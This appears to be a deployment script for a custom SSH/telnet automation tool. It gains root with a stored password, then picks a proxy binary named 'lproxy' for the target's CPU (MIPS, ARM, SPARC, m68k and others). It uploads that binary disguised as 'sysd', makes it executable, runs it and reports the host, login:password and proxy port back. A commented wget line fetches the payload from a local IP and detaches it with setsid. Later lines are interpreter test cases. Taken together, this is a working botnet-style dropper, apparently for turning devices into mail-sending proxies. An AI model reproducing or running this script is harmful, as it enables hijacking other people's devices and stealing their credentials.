

#if ! [ "$USER" = "root" ]
	sudo su
	#write $__pass
	su
	#synch
#endif

#if [ -x /var/tmp ]
	cd /var/tmp
#elseif [ -x /data/local ]
	cd /data/local
#endif

echo "$_proxy_port">./_p

##arch $march
#if [ $__is_win32 -eq 1 ]
	#set $path_to_lproxy_bin "C:\Users\I\Desktop\mail_sender\bin\lproxy"
#else
	#set $path_to_lproxy_bin "/etc/mail_sender/bin/lproxy"
#endif
	
#if [ -x sysd ]
	chmod 777 ./sysd
	./sysd
	#exit $__host $__port $__login:$__pass $_proxy_port
#endif

#if [ "$march" = "mips" ]
	#send "$path_to_lproxy_bin/lproxy.mipsel" sysd
	echo "">"sd"
	chmod 777 ./sysd
	export d=$(./sysd)
	#if ! [ $d = "l" ]
		#send "$path_to_lproxy_bin/lproxy.mips" sysd
	#endif
	rm "sd"
#elseif [ "$march" = "mipsel" ]
	#send "$path_to_lproxy_bin/lproxy.mipsel" sysd
#elseif [ "$march" = "x86" ]
	#send "$path_to_lproxy_bin/lproxy.x86" sysd
#elseif [ "$march" = "armv7l" ] || [ "$march" = "armv6l" ]
	#send "$path_to_lproxy_bin/lproxy.armv7l" sysd
	echo "">"sd"
	chmod 777 ./sysd
	export d=$(./sysd)
	#if ! [ $d = "l" ]
		#send "$path_to_lproxy_bin/lproxy.armv4l" sysd
	#endif
	rm "sd"
#elseif [ "$march" = "armv4l" ] || [ "$march" = "armv5l" ]
	#send "$path_to_lproxy_bin/lproxy.armv4l" sysd
#elseif [ "$march" = "sparc" ]
	#send "$path_to_lproxy_bin/lproxy.sparc" sysd
#elseif [ "$march" = "powerpc" ]
	#send "$path_to_lproxy_bin/lproxy.powerpc" sysd
#elseif [ "$march" = "m68k" ]
	#send "$path_to_lproxy_bin/lproxy.m68k" sysd
#elseif [ "$march" = "sh4" ]
	#send "$path_to_lproxy_bin/lproxy.m68k" sysd
#endif

##wget http://192.168.1.156/lproxy.$march -O sysd
##setsid ./sysd >/dev/null 2>&1 < /dev/null &
chmod 777 ./sysd
./sysd

#exit $__host $__port $__login:$__pass $_proxy_port

##__________________________________________________

#if [ 1 -eq 2 ]
	echo "if cond 0"
#elseif [ 3 -eq 2 ]
  #label kk
  #if [ 2 -eq 2 ]
    echo "else if cond 1"
  #endif

  #if [ 2 -eq 3 ]
  	echo "else if cond 2"
  #endif
#elseif [ 3 -eq 3 ]
  echo "else if cond 3"
  #if [ 5 -eq 5 ]
	echo "if cond 4"
  #elseif [ 2 -eq 2 ]
    echo "if cond 5"
  #else
  	echo "if cond 6"
  #endif
  #if [ 6 -eq 5 ]
	echo "if cond 12"
  #else
  	echo "if cond 13"
  #endif
  #goto kk
#elseif [ 7 -eq 7 ]
  echo "if cond 7"
#elseif [ 8 -eq 8 ]
  #if [ 5 -eq 2 ]
	echo "if cond 8"
	echo "if cond 8 s"
  #elseif [ 2 -eq 2 ]
    echo "if cond 9"
  #else
  	echo "if cond 10"
  #endif
  echo "if cond 11"
#else
  echo "else cond"

#endif

##exit "Complited"

if [ 0 -eq 0 ]; then
	echo "hello world"
fi
if [ 0 -eq 1 ]; then echo "1"; else echo "0"; fi

#send "C:\Users\I\Documents\Visual Studio 2015\Projects\cmd_ssh_telnet\cmds.sh" "cmds.sh"
##run "C:\Users\I\Desktop\test.bat" "1 hello" 2 3 "a b" 1 2 3 4 5
#run "C:\Users\I\Desktop\test.bat" $arg_hello1 "$arg2" $arg_hello1 "2 hello"  2 3 "v g" $arg2
sudo su -
#write $__pass

#if [ 1 -eq 1 ]

	#if [ -x /bin/uname ]
		echo $march
	#else
	#endif

	echo "some output"

	#set $var2 "nnnnn $__pass"
	#exit $__host $__port $__login:$__pass $proxy_port $var2 $march
	echo "equal"
	

	echo "equal2"
	#if [ "1" = "1" ]
		echo "[ 1 = 1 ]"
	#endif
#else
	echo "not equal"
	#if [ 1 -gt 3 ]
		echo "sdsafsdfsdf"
		echo "sdsafsdfsdf2"
	#else
		#if [ 5 -gt 3 ]
			echo "2222"
			echo "3333"
		#else
			echo "4444"
		#endif
	#endif
#endif

##arch var2
echo "complited"
#eof
